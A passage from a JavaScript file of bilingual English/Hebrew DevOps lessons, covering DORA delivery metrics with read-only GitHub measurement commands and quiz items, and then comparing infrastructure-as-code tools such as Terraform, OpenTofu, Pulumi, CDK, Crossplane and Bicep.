<p>החלטה אחת יכולה לקלקל כל אחד מהמספרים האלה: להפוך אותו ליעד. <strong>Goodhart's law</strong> אומר ש"כשמדד הופך ליעד, הוא מפסיק להיות מדד טוב". הפוך את תדירות ה-deploy ל-OKR של הצוות, ותקבל deploys ריקים. תגמל change failure rate נמוך, ואנשים יפסיקו לקרוא לדברים incidents. ספור PR-ים לכל מהנדס, וה-PR-ים יתפרקו לקונפטי. שלושה כללים שומרים על המספרים כנים:</p>
<ul>
<li>רק ברמת הצוות. אף פעם לא מדרגים אנשים לפי DORA או לפי מספר PR-ים.</li>
<li>תמיד מציגים מדד throughput ליד מדד יציבות.</li>
<li>משתמשים בהם כדי לשאול "איפה צוואר הבקבוק?", ונותנים לצוות שמחזיק את המערכת להחזיק גם את ה-dashboard.</li>
</ul>
<blockquote>⚠️ טיפ לפרודקשן: עוזרי קוד מבוססי AI מעלים מהר את ה-activity (יותר קוד, יותר PR-ים). הדוחות של DORA מ-2024 ומ-2025 מצאו שאימוץ AI גבוה יכול לבוא יחד עם יציבות delivery נמוכה יותר כשהמנות גדלות. הסתכל על גודל ה-PR ועל change failure rate, לא על שורות קוד.</blockquote>
<p>אז בוא נשאל את השאלה הזאת, איפה צוואר הבקבוק, על צוות לדוגמה.</p>`
      }
    },
    {
      h: { en: "The biggest box is waiting", he: "הקופסה הכי גדולה היא המתנה" },
      body: {
        en: `<p>Take a team with a median lead time of 4 days, and split it: coding 1.2 days, <strong>waiting for the first review 1.6 days</strong>, review 0.4 days, merge → prod 0.8 days (a nightly deploy and a manual approval). Faster typing wouldn't help much. The biggest box is usually waiting, not working.</p>
<p>Each kind of waiting has its own lever. Find the row that sounds like your team:</p>
<table>
<tr><th>Bottleneck</th><th>Lever</th><th>Typical effect</th></tr>
<tr><td>Big PRs</td><td>PR size norm (≈ &lt;400 changed lines), stacked diffs, feature flags</td><td>review time drops sharply; review quality rises</td></tr>
<tr><td>Review pickup</td><td>review SLA (e.g. first response &lt; 4 working hours), CODEOWNERS with rotations, Slack nudges</td><td>pickup from days to hours</td></tr>
<tr><td>Slow CI</td><td>caching, sharding, test impact analysis, faster runners; target p90 &lt; 10 min</td><td>fewer context switches, smaller batches</td></tr>
<tr><td>Flaky tests</td><td>quarantine + owner + fix SLA; track flake rate</td><td>no more "re-run until green"</td></tr>
<tr><td>Batched deploys</td><td>deploy on every merge, merge queue, automated canary instead of manual approval</td><td>merge → prod from a day to under an hour</td></tr>
<tr><td>Change approval board</td><td>replace with peer review + automated policy checks (DORA found heavyweight CABs correlate with worse performance)</td><td>removes multi-day waits</td></tr>
</table>
<p>Most of these levers are agreements between people, and not new tools. The first row also helps the others, because small PRs are picked up sooner and fail less.</p>
<blockquote>💡 Real world: start by measuring one thing for two weeks, the time from PR open to merge, by stage. Most teams discover one dominant wait, fix it within a month, and only then need a full metrics platform.</blockquote>
<p>Now you can answer the CTO. PRs per developer show activity. "Are we getting faster?" is answered by the lead time of the team against its own past, next to its change failure rate. To shorten the review stage, read <a href="#/lesson/pr-code-review-quality">Code Review and Quality Gates</a>. To shorten the way to prod, read <a href="#/lesson/release-engineering">Release Engineering</a>.</p>`,
        he: `<p>ניקח צוות עם lead time חציוני של 4 ימים, ונפרק אותו: coding לוקח 1.2 ימים, <strong>ההמתנה ל-review הראשון 1.6 ימים</strong>, ה-review עצמו 0.4 ימים, ומ-merge לפרוד 0.8 ימים (deploy לילי ואישור ידני). להקליד מהר יותר לא יעזור הרבה. הקופסה הכי גדולה היא בדרך כלל המתנה, לא עבודה.</p>
<p>לכל סוג של המתנה יש מנוף משלו. מצא את השורה שנשמעת כמו הצוות שלך:</p>
<table>
<tr><th>צוואר בקבוק</th><th>מנוף</th><th>השפעה טיפוסית</th></tr>
<tr><td>PR-ים גדולים</td><td>נורמה לגודל PR (בערך פחות מ-400 שורות), stacked diffs, feature flags</td><td>זמן ה-review יורד חזק; האיכות שלו עולה</td></tr>
<tr><td>Review pickup</td><td>SLA ל-review (למשל תגובה ראשונה תוך 4 שעות עבודה), CODEOWNERS עם רוטציה, תזכורות ב-Slack</td><td>pickup מימים לשעות</td></tr>
<tr><td>CI איטי</td><td>caching, sharding, test impact analysis, runners מהירים יותר; יעד p90 מתחת ל-10 דקות</td><td>פחות context switches, מנות קטנות יותר</td></tr>
<tr><td>Flaky tests</td><td>quarantine + בעלים + SLA לתיקון; למדוד flake rate</td><td>נגמר ה-"להריץ שוב עד שיהיה ירוק"</td></tr>
<tr><td>Deploys במנות</td><td>deploy על כל merge, merge queue, canary אוטומטי במקום אישור ידני</td><td>מ-merge לפרוד — מיום לפחות משעה</td></tr>
<tr><td>Change approval board</td><td>להחליף ב-peer review + בדיקות policy אוטומטיות (DORA מצאו ש-CAB כבד מתואם עם ביצועים גרועים יותר)</td><td>מוריד המתנות של כמה ימים</td></tr>
</table>
<p>רוב המנופים האלה הם הסכמות בין אנשים, ולא כלים חדשים. השורה הראשונה עוזרת גם לאחרות, כי PR-ים קטנים נבדקים מוקדם יותר ונכשלים פחות.</p>
<blockquote>💡 מהשטח: התחל במדידה של דבר אחד במשך שבועיים, הזמן מפתיחת PR עד merge, מפורק לשלבים. רוב הצוותים מגלים המתנה דומיננטית אחת, מתקנים אותה תוך חודש, ורק אז צריכים פלטפורמת מדדים מלאה.</blockquote>
<p>עכשיו אפשר לענות ל-CTO. מספר ה-PR-ים לכל מפתח מראה פעילות. על "אנחנו נעשים מהירים יותר?" עונה ה-lead time של הצוות מול העבר שלו, לצד ה-change failure rate. כדי לקצר את שלב ה-review, קרא על <a href="#/lesson/pr-code-review-quality">Code Review ושערי איכות</a>. כדי לקצר את הדרך לפרוד, קרא על <a href="#/lesson/release-engineering">Release Engineering</a>.</p>`
      }
    }
  ],
  diagram: "commit --coding--> PR open --pickup--> 1st review --review--> merge --deploy--> prod\n   |____________________________ lead time for changes ____________________________|\ndeploys/day (throughput)      failed deploys / deploys = CFR (stability)\nincident start -> restored = failed deployment recovery time",
  handsOn: [
    { cmd: "gh pr list --state merged --limit 200 --json number,createdAt,mergedAt,additions,deletions > prs.json", what: { en: "Pull merge data for the last 200 PRs to compute open → merge time and PR size distribution.", he: "למשוך נתוני merge של 200 ה-PR-ים האחרונים כדי לחשב זמן מפתיחה ל-merge והתפלגות גודל PR." } },
    { cmd: "jq '[.[] | ((.mergedAt|fromdate) - (.createdAt|fromdate))/3600] | sort | .[length/2|floor]' prs.json", what: { en: "Median hours from PR open to merge — the single most useful lead-time slice to start with.", he: "חציון השעות מפתיחת PR ועד merge — הפרוסה הכי שימושית של lead time להתחיל איתה." } },
    { cmd: "gh api 'repos/acme/api/deployments?environment=production&per_page=100' --jq '.[].created_at'", what: { en: "List production deployments recorded by GitHub environments to count deployment frequency.", he: "להציג את ה-deployments לפרוד ש-GitHub environments רשם, כדי לספור תדירות deploy." } },
    { cmd: "git log --since='30 days ago' --merges --first-parent main --format='%h %cI' | wc -l", what: { en: "Rough merge frequency into main over 30 days — a proxy for trunk-based behavior.", he: "הערכה גסה של תדירות ה-merge ל-main ב-30 יום — אינדיקציה להתנהגות trunk-based." } }
  ],
  mnemonic: {
    en: "Three for speed, two for safety — measure the team, never the person, and the biggest box is waiting.",
    he: "שלושה למהירות, שניים לבטיחות — מודדים צוות, אף פעם לא אדם, והקופסה הכי גדולה היא המתנה."
  },
  pitfalls: [
    { en: "Averaging lead time: a handful of ancient commits make the mean meaningless. Use median and p90 and break it into stages.", he: "לחשב ממוצע של lead time: כמה commits עתיקים הופכים את הממוצע לחסר משמעות. משתמשים בחציון וב-p90 ומפרקים לשלבים." },
    { en: "Counting a rollback as 'not a failure' because no incident was declared — CFR then measures your paperwork discipline, not quality.", he: "לא לספור rollback ככישלון כי לא הוכרז incident — ואז ה-CFR מודד את משמעת הניירת שלך, לא את האיכות." },
    { en: "Publishing per-engineer DORA or PR-count leaderboards. People optimize the number within weeks and trust collapses.", he: "לפרסם טבלאות דירוג של DORA או מספר PR-ים לכל מהנדס. תוך שבועות אנשים מבצעים אופטימיזציה למספר והאמון קורס." },
    { en: "Measuring only throughput after adopting AI tools: more PRs with bigger diffs can push change failure rate up while activity charts look great.", he: "למדוד רק throughput אחרי אימוץ כלי AI: יותר PR-ים עם diffs גדולים יותר יכולים להעלות את ה-change failure rate בזמן שגרפי ה-activity נראים מעולה." }
  ],
  interview: [
    {
      q: { en: "Leadership wants to use DORA metrics to rank teams. What do you advise?", he: "ההנהלה רוצה להשתמש במדדי DORA כדי לדרג צוותים. מה אתה ממליץ?" },
      a: { en: "Use them to find system bottlenecks and track each team against its own baseline, not to rank. Teams differ in context (a mobile app with store review vs a stateless API). Ranking triggers Goodhart: empty deploys, under-reported incidents. Pair throughput with stability, add a quarterly DevEx survey, and fund the platform work the data points to (CI speed, review latency).", he: "להשתמש בהם כדי למצוא צווארי בקבוק במערכת ולעקוב אחרי כל צוות מול ה-baseline של עצמו, לא כדי לדרג. לצוותים יש הקשרים שונים (אפליקציית mobile עם review של חנות מול API stateless). דירוג מפעיל את Goodhart: deploys ריקים, incidents שלא מדווחים. לזווג throughput עם יציבות, להוסיף סקר DevEx רבעוני, ולממן את עבודת ה-platform שהדאטה מצביע עליה (מהירות CI, זמן המתנה ל-review)." }
    },
    {
      q: { en: "How do you compute change failure rate in practice?", he: "איך מחשבים change failure rate בפועל?" },
      a: { en: "Denominator: successful production deployments in the window. Numerator: those deployments that needed remediation — rolled back, followed by a hotfix, or linked as cause of an incident. Make the link automatic where possible (pipeline tags rollbacks/hotfixes with the original deploy id) and add a required 'caused by deploy' field in incident postmortems.", he: "מכנה: deploys מוצלחים לפרוד בחלון הזמן. מונה: ה-deploys מתוכם שדרשו תיקון — עשו להם rollback, הגיע אחריהם hotfix, או שקושרו כגורם ל-incident. הופכים את הקישור לאוטומטי איפה שאפשר (ה-pipeline מתייג rollbacks ו-hotfixes עם ה-id של ה-deploy המקורי) ומוסיפים שדה חובה 'caused by deploy' ב-postmortems." }
    }
  ],
  quiz: [
    {
      q: { en: "Which pair are DORA's throughput metrics?", he: "איזה זוג הם מדדי ה-throughput של DORA?" },
      options: [
        { en: "Change failure rate and recovery time", he: "Change failure rate וזמן התאוששות" },
        { en: "Deployment frequency and lead time for changes", he: "Deployment frequency ו-lead time for changes" },
        { en: "Lines of code and PR count", he: "שורות קוד ומספר PR-ים" },
        { en: "Uptime and latency", he: "Uptime ו-latency" }
      ],
      answer: 1,
      explain: { en: "Throughput = how fast changes flow (frequency, lead time, and today also recovery time). Stability = how often they go wrong (CFR, rework rate).", he: "Throughput = כמה מהר שינויים זורמים (תדירות, lead time, והיום גם זמן התאוששות). יציבות = כמה פעמים הם משתבשים (CFR, rework rate)." }
    },
    {
      q: { en: "Why did DORA rename 'time to restore service' to 'failed deployment recovery time'?", he: "למה DORA שינו את השם 'time to restore service' ל-'failed deployment recovery time'?" },
      options: [
        { en: "To include all outages, including cloud provider failures", he: "כדי לכלול את כל התקלות, גם נפילות של ספק הענן" },
        { en: "To focus on recovering from failures caused by your own changes, excluding unrelated outages", he: "כדי להתמקד בהתאוששות מתקלות שנגרמו מהשינויים שלך, בלי תקלות שלא קשורות" },
        { en: "Because MTTR was trademarked", he: "כי MTTR הוא סימן רשום" },
        { en: "To measure time to detect instead", he: "כדי למדוד במקום זה זמן זיהוי" }
      ],
      answer: 1,
      explain: { en: "The metric is about the delivery process: how quickly you recover when a deployment goes wrong. A region outage says little about your pipeline.", he: "המדד עוסק בתהליך ה-delivery: כמה מהר מתאוששים כש-deploy משתבש. נפילה של region אומרת מעט מאוד על ה-pipeline שלך." }
    },
    {
      q: { en: "A team's median lead time is 4 days; 1.6 days are 'waiting for first review'. Best first lever?", he: "ה-lead time החציוני של צוות הוא 4 ימים; 1.6 ימים מתוכם הם 'המתנה ל-review ראשון'. מה המנוף הראשון הכי טוב?" },
      options: [
        { en: "Buy faster CI runners", he: "לקנות runners מהירים יותר ל-CI" },
        { en: "Add a manual QA stage", he: "להוסיף שלב QA ידני" },
        { en: "Review SLA, smaller PRs and CODEOWNERS rotations", he: "SLA ל-review, PR-ים קטנים יותר ורוטציה ב-CODEOWNERS" },
        { en: "Set a deploys-per-engineer target", he: "לקבוע יעד deploys לכל מהנדס" }
      ],
      answer: 2,
      explain: { en: "Attack the largest stage. Pickup latency is a social/process bottleneck: smaller PRs are picked up faster, and an explicit review SLA with rotations removes 'someone else will review it'.", he: "תוקפים את השלב הכי גדול. זמן ה-pickup הוא צוואר בקבוק חברתי ותהליכי: PR-ים קטנים נלקחים מהר יותר, ו-SLA מפורש ל-review עם רוטציה מעלים את ה-'מישהו אחר כבר יעשה review'." }
    },
    {
      q: { en: "Which is a Goodhart failure?", he: "מה מהבאים הוא כישלון של Goodhart?" },
      options: [
        { en: "Tracking CFR alongside deploy frequency", he: "לעקוב אחרי CFR לצד תדירות deploy" },
        { en: "A bonus tied to deploys/week, followed by a spike in no-op deploys", he: "בונוס שקשור ל-deploys בשבוע, ואחריו קפיצה ב-deploys שלא משנים כלום" },
        { en: "Comparing a team to its own baseline", he: "להשוות צוות ל-baseline של עצמו" },
        { en: "Surveying developers about friction", he: "לסקור מפתחים לגבי חיכוך" }
      ],
      answer: 1,
      explain: { en: "Once the number is the target, people move the number instead of the outcome it was meant to reflect.", he: "ברגע שהמספר הוא היעד, אנשים מזיזים את המספר במקום את התוצאה שהוא אמור לשקף." }
    }
  ],
  related: ["cloud-cicd", "release-engineering", "rel-incident-management", "staff-platform-engineering", "pr-code-review-quality"]
});

/* ------------------------------------------------------------------ 4. The IaC landscape */
window.INFRA.lessons.push({
  id: "iac-landscape",
  track: "cloud",
  order: 63,
  icon: "🗺️",
  level: 3,
  minutes: 15,
  title: { en: "The IaC Landscape: Terraform, OpenTofu, Pulumi, CDK, Crossplane, Bicep, Ansible", he: "מפת ה-IaC: Terraform, OpenTofu, Pulumi, CDK, Crossplane, Bicep, Ansible" },
  tldr: {
    en: "Pick an IaC tool by who writes it and how it reconciles: HCL plan/apply (Terraform/OpenTofu), general-purpose code (Pulumi, AWS CDK), cloud-native templates with no state file (Bicep, CloudFormation), or a continuously reconciling Kubernetes control plane (Crossplane) — and keep configuration management (Ansible) for what runs inside the machines.",
    he: "בוחרים כלי IaC לפי מי כותב אותו ואיך הוא עושה reconcile: HCL עם plan/apply (Terraform/OpenTofu), קוד בשפה רגילה (Pulumi, AWS CDK), templates של הענן עצמו בלי קובץ state (Bicep, CloudFormation), או control plane של Kubernetes שעושה reconcile כל הזמן (Crossplane) — ומשאירים configuration management (Ansible) למה שרץ בתוך המכונות."
  },
  intro: {
    en: `<p>A new platform team has its first meeting. One engineer knows Terraform, another wants to write TypeScript, a third asks "why not Crossplane, we already have Kubernetes?", and someone mentions that Terraform "isn't open source anymore". An hour later there are seven names on the board and no decision.</p>
<p>The names are easier to sort than it seems, because three questions separate them: who writes the code, who remembers what exists (the state), and what makes reality match. By the end you'll be able to ask these questions about any tool, choose one for a given team, and bring an account that was built by hand under control.</p>`,
    he: `<p>פגישה ראשונה של צוות platform חדש. מהנדס אחד מכיר Terraform, אחר רוצה לכתוב TypeScript, שלישי שואל "למה לא Crossplane, הרי כבר יש לנו Kubernetes?", ומישהו מזכיר ש-Terraform "כבר לא open source". אחרי שעה יש שבעה שמות על הלוח ואין החלטה.</p>
<p>קל יותר למיין את השמות ממה שנדמה, כי שלוש שאלות מפרידות ביניהם: מי כותב את הקוד, מי זוכר מה קיים (ה-state), ומה גורם למציאות להתאים. בסוף תדע לשאול את השאלות האלה על כל כלי, לבחור אחד לצוות מסוים, ולהכניס לסדר חשבון ענן שנבנה ביד.</p>`
  },
  analogy: {
    en: "Building a house. Terraform is an architect's blueprint plus a contractor you call when you want changes: he compares the plan to the house and does the diff. Pulumi and CDK let you write the blueprint in a real programming language. Crossplane is a full-time building manager who walks the house every minute and puts back anything that doesn't match the plan. Ansible is the interior decorator: it doesn't pour foundations, it configures what's inside the rooms.",
    he: "בניית בית. Terraform זה תוכנית של אדריכל ועוד קבלן שאתה מזמין כשאתה רוצה שינוי: הוא משווה את התוכנית לבית ועושה את ה-diff. Pulumi ו-CDK נותנים לך לכתוב את התוכנית בשפת תכנות אמיתית. Crossplane זה אב בית במשרה מלאה שמסתובב בבית כל דקה ומחזיר למקום כל מה שלא מתאים לתוכנית. Ansible זה מעצב הפנים: הוא לא יוצק יסודות, הוא מגדיר את מה שבתוך החדרים."
  },
  sections: [
    {
      h: { en: "Terraform or OpenTofu: what the license changed", he: "Terraform או OpenTofu: מה הרישיון שינה" },
      body: {
        en: `<p>Start with the rumor about the license. In both tools you describe the desired state in HCL files. The tool compares them with a state file, shows a plan, and applies it when you approve. Until 2023 there was only one of them.</p>
<p>In August 2023 HashiCorp moved Terraform (from 1.6) from the open-source MPL 2.0 to the <strong>Business Source License 1.1</strong>. It's still free to use, but you may not offer a product that competes with HashiCorp's commercial ones. Vendors such as Spacelift, env0, Gruntwork and Harness took the last MPL version and forked it as <strong>OpenTofu</strong>, under the Linux Foundation. OpenTofu 1.6.0 was released in January 2024, and the project later joined the CNCF. IBM completed its acquisition of HashiCorp in early 2025.</p>
<p>If you only run Terraform inside your company, the BSL changes nothing legally for most users. The choice is about who governs the project, and about features:</p>
<table>
<tr><th></th><th>Terraform (HashiCorp/IBM)</th><th>OpenTofu (Linux Foundation)</th></tr>
<tr><td>License</td><td>BSL 1.1</td><td>MPL 2.0</td></tr>
<tr><td>Ecosystem</td><td>HCP Terraform, Stacks, Sentinel, registry.terraform.io</td><td>registry.opentofu.org mirrors the same providers</td></tr>
<tr><td>Notable features</td><td>Terraform Stacks, ephemeral resources, write-only attributes (the last two are also in OpenTofu since 1.11)</td><td>native state encryption (1.7), <code>for_each</code> on providers, <code>-exclude</code>, early variable evaluation in backends/module sources</td></tr>
<tr><td>Migration</td><td colspan="2">drop-in for 1.5.x/1.6.x configs: <code>tofu init</code> reads the same state; diverging features make going back harder over time</td></tr>
</table>
<p>At the point of the fork both had the same HCL and the same state format, and they still use the same providers (the AWS, Azure and Google ones are MPL). That's why moving over is easy at first. Each feature that exists on only one side makes the way back harder.</p>
<blockquote>💡 Real world: teams that build an internal platform on top of Terraform, or want state encryption without a commercial backend, tend to pick OpenTofu. Teams on HCP Terraform with Sentinel policies tend to stay. Either way, pin the binary version (<code>required_version</code>), and never let laptops and pipelines run different ones.</blockquote>
<p>Both ask you to learn HCL. What about the engineer who wants TypeScript?</p>`,
        he: `<p>נתחיל מהשמועה על הרישיון. בשני הכלים מתארים את ה-desired state בקבצי HCL. הכלי משווה אותם לקובץ state, מראה plan, ומבצע אותו כשאתה מאשר. עד 2023 היה רק אחד כזה.</p>
<p>באוגוסט 2023 HashiCorp העבירו את Terraform (מגרסה 1.6) מרישיון ה-open source MPL 2.0 ל-<strong>Business Source License 1.1</strong>. השימוש עדיין חינם, אבל אסור להציע מוצר שמתחרה במוצרים המסחריים של HashiCorp. ספקים כמו Spacelift, env0, Gruntwork ו-Harness לקחו את גרסת ה-MPL האחרונה ועשו לה fork בשם <strong>OpenTofu</strong>, תחת ה-Linux Foundation. הגרסה OpenTofu 1.6.0 יצאה בינואר 2024, והפרויקט הצטרף מאוחר יותר ל-CNCF. ב-IBM השלימו את הרכישה של HashiCorp בתחילת 2025.</p>
<p>אם אתה רק מריץ Terraform בתוך החברה, ה-BSL לא משנה כלום מבחינה משפטית לרוב המשתמשים. הבחירה היא מי מנהל את הפרויקט, ואילו features יש:</p>
<table>
<tr><th></th><th>Terraform (HashiCorp/IBM)</th><th>OpenTofu (Linux Foundation)</th></tr>
<tr><td>רישיון</td><td>BSL 1.1</td><td>MPL 2.0</td></tr>
<tr><td>אקוסיסטם</td><td>HCP Terraform, Stacks, Sentinel, registry.terraform.io</td><td>registry.opentofu.org משקף את אותם providers</td></tr>
<tr><td>Features בולטים</td><td>Terraform Stacks, ephemeral resources, write-only attributes (השניים האחרונים קיימים גם ב-OpenTofu מגרסה 1.11)</td><td>הצפנת state מובנית (1.7), <code>for_each</code> על providers, <code>-exclude</code>, הערכה מוקדמת של משתנים ב-backends ובמקורות של modules</td></tr>
<tr><td>מיגרציה</td><td colspan="2">drop-in ל-configs של 1.5.x/1.6.x: <code>tofu init</code> קורא את אותו state; ה-features שמתפצלים הופכים את החזרה לקשה יותר עם הזמן</td></tr>
</table>
<p>בנקודת ה-fork לשניהם היו אותו HCL ואותו פורמט state, והם עדיין משתמשים באותם providers (אלה של AWS, Azure ו-Google הם ברישיון MPL). לכן קל לעבור בהתחלה. כל feature שקיים רק בצד אחד מקשה על הדרך חזרה.</p>
<blockquote>💡 מהשטח: צוותים שבונים platform פנימי מעל Terraform, או רוצים הצפנת state בלי backend מסחרי, נוטים לבחור OpenTofu. צוותים על HCP Terraform עם policies של Sentinel נוטים להישאר. בכל מקרה, נעל את גרסת הבינארי (<code>required_version</code>), ואף פעם אל תיתן ללפטופים ול-pipelines להריץ גרסאות שונות.</blockquote>
<p>שניהם דורשים ללמוד HCL. ומה עם המהנדס שרוצה TypeScript?</p>`
      }
    },
    {
      h: { en: "Infrastructure in a programming language", he: "תשתית בשפת תכנות" },
      body: {
        en: `<p><strong>Pulumi</strong> (Apache 2.0) lets you declare infrastructure in TypeScript, Python, Go, C#, Java or YAML. Your program doesn't create anything by itself. It builds a graph of the desired state, and the engine compares it with the stored state (in Pulumi Cloud, or in your own S3, Azure Blob or GCS) and calls the providers. Many of those are wrapped Terraform providers, so the coverage is similar. Here three buckets come from one ordinary loop:</p>
<pre>import * as aws from "@pulumi/aws";
const envs = ["dev", "staging", "prod"];
for (const env of envs) {
  new aws.s3.Bucket(\`logs-\${env}\`, {
    tags: { env, owner: "platform" },
    forceDestroy: env !== "prod",
  });
}
// pulumi preview  -&gt; plan;  pulumi up -&gt; apply</pre>
<p>Notice <code>forceDestroy</code>, which is true everywhere except in prod. You also get types, unit tests, autocomplete in the IDE, and packages for sharing. The risk comes from the same place: real code invites cleverness, and a 600-line class hierarchy is harder to review than flat HCL. Keep the programs declarative and boring.</p>
<p><strong>AWS CDK</strong> looks similar but works differently. From TS, Python, Java, C# or Go it generates <strong>CloudFormation</strong> templates, in three levels of building blocks (constructs). L1 matches a CloudFormation resource 1:1, L2 adds sane defaults (an <code>s3.Bucket</code> with encryption and a removal policy), and L3 "patterns" build a whole stack, such as an ALB with a Fargate service. CloudFormation holds the state, so there is no file to manage. In return you get its speed and its limits (500 resources per stack).</p>
<p>You may also find <strong>CDK for Terraform (CDKTF)</strong> in older articles. HashiCorp deprecated it and stopped maintaining it in December 2025, so don't start new projects on it. Teams that want code on top of Terraform providers usually move to Pulumi, or generate plain HCL/JSON and stay on Terraform or OpenTofu.</p>
<p>In CDK, the cloud itself remembers what exists. Who else works without a state file?</p>`,
        he: `<p><strong>Pulumi</strong> (ברישיון Apache 2.0) נותן להגדיר תשתית ב-TypeScript, Python, Go, C#, Java או YAML. התוכנית שלך לא יוצרת שום דבר בעצמה. היא בונה גרף של ה-desired state, והמנוע משווה אותו ל-state השמור (ב-Pulumi Cloud, או אצלך ב-S3, ב-Azure Blob או ב-GCS) וקורא ל-providers. הרבה מהם הם providers של Terraform בעטיפה, ולכן הכיסוי דומה. כאן שלושה buckets יוצאים מלולאה רגילה אחת:</p>
<pre>import * as aws from "@pulumi/aws";
const envs = ["dev", "staging", "prod"];
for (const env of envs) {
  new aws.s3.Bucket(\`logs-\${env}\`, {
    tags: { env, owner: "platform" },
    forceDestroy: env !== "prod",
  });
}
// pulumi preview  -&gt; plan;  pulumi up -&gt; apply</pre>
<p>שים לב ל-<code>forceDestroy</code>, שהוא true בכל מקום חוץ מפרוד. מקבלים גם types, unit tests, השלמה אוטומטית ב-IDE ו-packages לשיתוף. הסיכון מגיע מאותו מקום: קוד אמיתי מזמין התחכמות, והיררכיית classes של 600 שורות קשה יותר ל-review מ-HCL שטוח. שמור על התוכניות דקלרטיביות ומשעממות.</p>
<p><strong>AWS CDK</strong> נראה דומה אבל עובד אחרת. מקוד ב-TS, Python, Java, C# או Go הוא מייצר templates של <strong>CloudFormation</strong>, בשלוש רמות של אבני בניין (constructs). רמה L1 מתאימה 1:1 ל-resource של CloudFormation, רמה L2 מוסיפה ברירות מחדל שפויות (<code>s3.Bucket</code> עם הצפנה ו-removal policy), ורמה L3, שנקראת "patterns", בונה stack שלם, למשל ALB עם שירות Fargate. ה-state נמצא ב-CloudFormation, ולכן אין קובץ לנהל. בתמורה מקבלים את המהירות והמגבלות שלו (500 resources ל-stack).</p>
<p>במאמרים ישנים אפשר לפגוש גם את <strong>CDK for Terraform (CDKTF)</strong>. ב-HashiCorp סימנו אותו כ-deprecated והפסיקו לתחזק אותו בדצמבר 2025, ולכן לא מתחילים עליו פרויקטים חדשים. צוותים שרוצים קוד מעל providers של Terraform עוברים בדרך כלל ל-Pulumi, או מייצרים HCL או JSON רגיל ונשארים על Terraform או OpenTofu.</p>
<p>ב-CDK הענן עצמו זוכר מה קיים. מי עוד עובד בלי קובץ state?</p>`
      }
    },
    {
      h: { en: "When the platform holds the state", he: "כשהפלטפורמה מחזיקה את ה-state" },
      body: {
        en: `<p>Three tools do, and the most different one is <strong>Crossplane</strong> (CNCF). It turns a Kubernetes cluster into a control plane for cloud resources. Its providers install CRDs (<code>Bucket</code>, <code>RDSInstance</code>, <code>VirtualNetwork</code>), and controllers compare them with the cloud all the time. If someone changes a resource by hand, it's corrected within minutes, and nobody runs apply.</p>
<p>A platform team can also publish its own API. A <strong>CompositeResourceDefinition (XRD)</strong> defines the new type, and a <strong>Composition</strong> (implemented by composition functions) says what is created behind it. Then this is all that an app team writes to get a database:</p>
<pre>apiVersion: platform.acme.io/v1alpha1
kind: PostgresDatabase
metadata:
  name: orders-db
  namespace: orders
spec:
  size: medium          # platform maps this to db.r6g.large, 200 GiB gp3, Multi-AZ
  version: "16"</pre>
<p>Behind <code>size: medium</code> come an RDS instance, a subnet group, a security group and a Secret with the connection details. Apps and infrastructure now share one API, with kubectl, Argo CD, RBAC and admission policies.</p>
<p>It has a price. You now run a critical control plane, there is no "plan" to review before a change, and debugging means reading the events and conditions of controllers. Crossplane v2 (2025) made composite resources namespaced, and lets them include any Kubernetes resource, not only cloud ones.</p>
<p><strong>Bicep</strong> is Azure's language, and it compiles to <strong>ARM</strong> JSON. There is no state file, because Azure Resource Manager itself is the source of truth. The plan is a command, <code>az deployment group what-if</code>, shown here in the last line:</p>
<pre>resource sa 'Microsoft.Storage/storageAccounts@2023-05-01' = {
  name: 'acmelogs\${uniqueString(resourceGroup().id)}'
  location: resourceGroup().location
  sku: { name: 'Standard_ZRS' }
  kind: 'StorageV2'
  properties: { minimumTlsVersion: 'TLS1_2', allowBlobPublicAccess: false }
}
// az deployment group what-if -g rg-logs -f main.bicep</pre>
<p><strong>Deployment stacks</strong> add managed deletion, and deny-assignments that block changes made outside the process. For an Azure-only company Bicep is the best choice. Anywhere else it's useless.</p>
<p><strong>CloudFormation</strong> is the AWS equivalent. AWS keeps the state, <strong>change sets</strong> are the plan, drift detection is built in, and StackSets roll out to many accounts. It's slower and AWS-only, but there's nothing to host, and some new AWS features are supported from the first day.</p>
<p>All the tools so far create resources. Who sets up what is inside the machine?</p>`,
        he: `<p>שלושה כלים, והשונה ביותר הוא <strong>Crossplane</strong> (פרויקט CNCF). הוא הופך cluster של Kubernetes ל-control plane למשאבי ענן. ה-providers שלו מתקינים CRDs (כמו <code>Bucket</code>, <code>RDSInstance</code> ו-<code>VirtualNetwork</code>), ו-controllers משווים אותם לענן כל הזמן. אם מישהו משנה משאב ביד, זה מתוקן תוך דקות, ואף אחד לא מריץ apply.</p>
<p>צוות platform יכול גם לפרסם API משלו. <strong>CompositeResourceDefinition (XRD)</strong> מגדיר את הסוג החדש, ו-<strong>Composition</strong> (שממומש עם composition functions) אומר מה נוצר מאחוריו. ואז זה כל מה שצוות אפליקציה כותב כדי לקבל מסד נתונים:</p>
<pre>apiVersion: platform.acme.io/v1alpha1
kind: PostgresDatabase
metadata:
  name: orders-db
  namespace: orders
spec:
  size: medium          # platform maps this to db.r6g.large, 200 GiB gp3, Multi-AZ
  version: "16"</pre>
<p>מאחורי <code>size: medium</code> נוצרים RDS instance, subnet group, security group ו-Secret עם פרטי החיבור. לאפליקציות ולתשתית יש עכשיו API אחד, עם kubectl, Argo CD, RBAC ו-admission policies.</p>
<p>יש לזה מחיר. אתה מריץ עכשיו control plane קריטי, אין "plan" לעבור עליו לפני שינוי, ו-debug אומר לקרוא events ו-conditions של controllers. Crossplane v2 (שיצא ב-2025) הפך composite resources ל-namespaced, ומאפשר לכלול בהם כל resource של Kubernetes, לא רק משאבי ענן.</p>
<p><strong>Bicep</strong> היא השפה של Azure, והיא מתקמפלת ל-JSON של <strong>ARM</strong>. אין קובץ state, כי ה-Azure Resource Manager עצמו הוא מקור האמת. ה-plan הוא פקודה, <code>az deployment group what-if</code>, שמופיעה כאן בשורה האחרונה:</p>
<pre>resource sa 'Microsoft.Storage/storageAccounts@2023-05-01' = {
  name: 'acmelogs\${uniqueString(resourceGroup().id)}'
  location: resourceGroup().location
  sku: { name: 'Standard_ZRS' }
  kind: 'StorageV2'
  properties: { minimumTlsVersion: 'TLS1_2', allowBlobPublicAccess: false }
}
// az deployment group what-if -g rg-logs -f main.bicep</pre>
<p><strong>Deployment stacks</strong> מוסיפים מחיקה מנוהלת, ו-deny-assignments שחוסמים שינויים מחוץ לתהליך. לחברה שהיא רק על Azure, Bicep היא הבחירה הכי טובה. בכל מקום אחר היא חסרת תועלת.</p>
